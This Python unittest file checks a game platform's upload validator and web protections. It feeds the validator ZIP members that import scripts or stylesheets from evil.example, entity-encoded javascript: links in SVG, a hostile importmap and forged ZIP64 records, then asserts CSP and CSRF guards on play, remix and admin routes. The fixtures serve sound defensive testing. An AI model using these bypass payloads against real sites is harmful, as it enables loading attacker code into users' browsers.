"""Friday playbook round 2: cross-pollinate bypass classes across surfaces.

Seeds from round-1 lanes (not a cold re-dispatch):
- B encoded schemes → ZIP members / CSS / SVG
- A ZIP64 / path → extract_zip_to
- E CSRF → remix and admin mutations
- F playable_entry jail → play-frame
"""
from __future__ import annotations

import io
import os
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path


ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

os.environ.setdefault("CBG_DEV", "1")
os.environ.setdefault("CBG_SKIP_DOTENV", "1")
os.environ.setdefault("SECRET_KEY", "security-gauntlet-secret-key-32chars!!")

from app.services.game_validate import (  # noqa: E402
    extract_zip_to,
    validate_html_document,
    validate_zip_bytes,
)


def _zip_bytes(files):
    payload = io.BytesIO()
    with zipfile.ZipFile(payload, "w") as archive:
        for name, content in files:
            archive.writestr(name, content)
    return payload.getvalue()


class Round2EncodingAcrossLayers(unittest.TestCase):
    def test_literal_http_import_in_js_member_is_rejected(self):
        result = validate_zip_bytes(_zip_bytes([
            ("index.html", "<!doctype html><html><script src='g.js'></script></html>"),
            ("g.js", 'import("http://evil.example/x")'),
        ]))
        self.assertFalse(result["ok"], result)

    def test_entity_javascript_in_svg_member_is_rejected(self):
        result = validate_zip_bytes(_zip_bytes([
            ("index.html", "<!doctype html><html><img src='i.svg'></html>"),
            (
                "i.svg",
                '<svg xmlns="http://www.w3.org/2000/svg">'
                '<a href="javascript&#58;alert(1)">x</a></svg>',
            ),
        ]))
        self.assertFalse(result["ok"], result)

    def test_entity_and_plain_http_in_css_import_are_rejected(self):
        for address in ('http://evil.example/x.css', 'http&#58;//evil.example/x.css'):
            with self.subTest(address=address):
                result = validate_zip_bytes(_zip_bytes([
                    ("index.html", "<!doctype html><html><link rel='stylesheet' href='x.css'></html>"),
                    ("x.css", f'@import url("{address}")'),
                ]))
                self.assertFalse(result["ok"], result)

    def test_importmap_http_is_rejected(self):
        result = validate_html_document(
            '<!doctype html><html><script type="importmap">'
            '{"imports":{"x":"http://evil.example/x.js"}}</script></html>'
        )
        self.assertFalse(result["ok"], result)


class Round2Zip64Extract(unittest.TestCase):
    def test_zip64_locator_gap_is_rejected_before_extract(self):
        from tests.test_security_gauntlet_w2a_archive import _inject_zip64_records, HTML

        payload = _inject_zip64_records(_zip_bytes([("index.html", HTML)]))
        result = validate_zip_bytes(payload)
        self.assertFalse(result["ok"], result)
        self.assertTrue(any("ZIP64" in item for item in result["errors"]), result)
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(ValueError):
                extract_zip_to(payload, Path(tmp) / "out")


class Round2FormCspNotValidator(unittest.TestCase):
    def test_form_action_https_is_allowed_by_validator_but_player_csp_blocks_forms(self):
        html = (
            "<!doctype html><html><form action='https://portal.classboardgames.com/dashboard'>"
            "<button>x</button></form></html>"
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)
        import inspect
        from app.routes import api_play

        source = inspect.getsource(api_play._game_document_csp)
        self.assertIn("form-action 'none'", source)
        self.assertIn("child-src 'none'", source)
        # D101: a form's Submit reaches the game's own code; form-action 'none' (above) still blocks every form.
        self.assertIn('"sandbox allow-scripts allow-pointer-lock allow-forms; "', source)
        self.assertNotIn("allow-same-origin", source)


class Round2AuthzCsrf(unittest.TestCase):
    def setUp(self):
        import tempfile as tf

        self._tmp = tf.TemporaryDirectory()
        os.environ.update({
            "STORAGE_ROOT": self._tmp.name,
            "DATABASE_PATH": str(Path(self._tmp.name) / "r2.sqlite3"),
            "DATABASE_URL": "",
            "SECRET_KEY": "security-gauntlet-secret-key-32chars!!",
            "CBG_DEV": "1",
            "CBG_SKIP_DOTENV": "1",
            "MAIL_ENABLED": "0",
            "ADMIN_BOOTSTRAP_USERNAME": "",
            "ADMIN_BOOTSTRAP_EMAIL": "",
            "ADMIN_BOOTSTRAP_PASSWORD": "",
        })
        for name in list(sys.modules):
            if name == "app" or name.startswith("app."):
                del sys.modules[name]
        from app import create_app

        self.app = create_app()
        self.client = self.app.test_client()

    def tearDown(self):
        self._tmp.cleanup()

    def test_remix_without_csrf_is_400(self):
        response = self.client.post("/dashboard/games/1/remix-from")
        self.assertEqual(response.status_code, 400)

    def test_admin_game_status_without_csrf_is_400_or_redirect_login(self):
        response = self.client.post("/admin/games/1/status", data={"status": "published"})
        # CSRF must run before login_required. 302-to-login is the unauthenticated
        # outcome when the factory CSRF guard is deleted.
        self.assertEqual(response.status_code, 400)


if __name__ == "__main__":
    unittest.main()
